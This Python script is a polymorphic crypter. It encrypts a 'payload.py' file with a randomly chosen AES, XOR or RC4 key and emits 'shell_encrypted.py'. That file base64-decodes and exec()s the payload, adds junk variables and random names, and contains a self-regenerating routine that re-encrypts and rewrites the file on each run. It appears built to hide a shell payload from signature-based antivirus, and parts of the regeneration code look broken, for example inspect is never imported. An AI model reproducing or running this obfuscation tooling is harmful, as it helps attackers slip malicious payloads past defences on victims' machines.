import random
import string
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from arc4 import ARC4

with open("payload.py", "rb") as f:
    payload = f.read()

def rand_key(length=16):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length)).encode()

def xor_encrypt(data, key):
    return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

def aes_encrypt(data, key):
    cipher = AES.new(key, AES.MODE_CBC, iv=b'1234567890123456')
    return cipher.encrypt(pad(data, AES.block_size))

def rc4_encrypt(data, key):
    return ARC4(key).encrypt(data)

algorithms = {
    "AES": aes_encrypt,
    "XOR": xor_encrypt,
    "RC4": rc4_encrypt
}

algorithm = random.choice(list(algorithms.keys()))
key = rand_key()
cipher_text = algorithms[algorithm](payload, key)

cipher_b64 = base64.b64encode(cipher_text).decode()
key_b64 = base64.b64encode(key).decode()

def random_var():
    return ''.join(random.choices(string.ascii_letters, k=random.randint(6, 12)))

code_var = random_var()
key_var = random_var()
junk_lines = [f"{random_var()} = {random.randint(1000,9999)}" for _ in range(random.randint(2, 5))]

with open("shell_encrypted.py", "w") as f:
    f.write("#!/usr/bin/env python3\n")
    f.write("import base64\nimport os\n")
    f.write("from Crypto.Cipher import AES\nfrom Crypto.Util.Padding import unpad, pad\n")
    f.write("from arc4 import ARC4\nimport random, string\n\n")

    f.write("# --- Junk lines ---\n" + "\n".join(junk_lines) + "\n\n")

    f.write(f"{code_var} = base64.b64decode('{cipher_b64}')\n")
    f.write(f"{key_var} = base64.b64decode('{key_b64}')\n\n")

    if algorithm == "AES":
        f.write(f"exec(unpad(AES.new({key_var}, AES.MODE_CBC, iv=b'1234567890123456').decrypt({code_var}), AES.block_size))\n\n")
    elif algorithm == "XOR":
        f.write(f"exec(bytes([b ^ {key_var}[i % len({key_var})] for i, b in enumerate({code_var})]))\n\n")
    elif algorithm == "RC4":
        f.write(f"exec(ARC4({key_var}).decrypt({code_var}))\n\n")

    f.write("""
def rand_key(length=16):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length)).encode()

def xor_encrypt(data, key):
    return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

def aes_encrypt(data, key):
    return AES.new(key, AES.MODE_CBC, iv=b'1234567890123456').encrypt(pad(data, AES.block_size))

def rc4_encrypt(data, key):
    return ARC4(key).encrypt(data)

def random_var():
    return ''.join(random.choices(string.ascii_letters, k=random.randint(6, 12)))

def regenerate_self():
    with open(__file__, "rb") as f:
        lines = f.readlines()
    payload = b''\n""")

    f.write(f"    start = False\n")
    f.write(f"    for line in lines:\n")
    f.write(f"        if b'def regenerate_self()' in line:\n")
    f.write(f"            break\n")
    f.write(f"        payload += line\n")
    f.write(f"""
    algos = {{
        "AES": aes_encrypt,
        "XOR": xor_encrypt,
        "RC4": rc4_encrypt
    }}
    algo = random.choice(list(algos.keys()))
    key = rand_key()
    data = algos[algo](payload, key)
    code_b64 = base64.b64encode(data).decode()
    key_b64 = base64.b64encode(key).decode()
    var1 = random_var()
    var2 = random_var()
    junk = [f"{{random_var()}} = {{random.randint(1000,9999)}}" for _ in range(random.randint(2,5))]

    with open(__file__, "w") as f:
        f.write("#!/usr/bin/env python3\\nimport base64, os\\nfrom Crypto.Cipher import AES\\nfrom Crypto.Util.Padding import pad, unpad\\nfrom arc4 import ARC4\\nimport random, string\\n\\n")
        f.write("\\n".join(junk) + "\\n\\n")
        f.write(f"{{var1}} = base64.b64decode('{{code_b64}}')\\n")
        f.write(f"{{var2}} = base64.b64decode('{{key_b64}}')\\n")
        if algo == "AES":
            f.write(f"exec(unpad(AES.new({{var2}}, AES.MODE_CBC, iv=b'1234567890123456').decrypt({{var1}}), AES.block_size))\\n\\n")
        elif algo == "XOR":
            f.write(f"exec(bytes([b ^ {{var2}}[i % len({{var2}})] for i, b in enumerate({{var1}})]))\\n\\n")
        elif algo == "RC4":
            f.write(f"exec(ARC4({{var2}}).decrypt({{var1}}))\\n\\n")
        f.write(inspect.getsource(rand_key) + "\\n")
        f.write(inspect.getsource(xor_encrypt) + "\\n")
        f.write(inspect.getsource(aes_encrypt) + "\\n")
        f.write(inspect.getsource(rc4_encrypt) + "\\n")
        f.write(inspect.getsource(random_var) + "\\n")
        f.write(inspect.getsource(regenerate_self))

regenerate_self()
""")

print(f"[+] Self-modifying shell_encrypted.py generated using {algorithm}.")
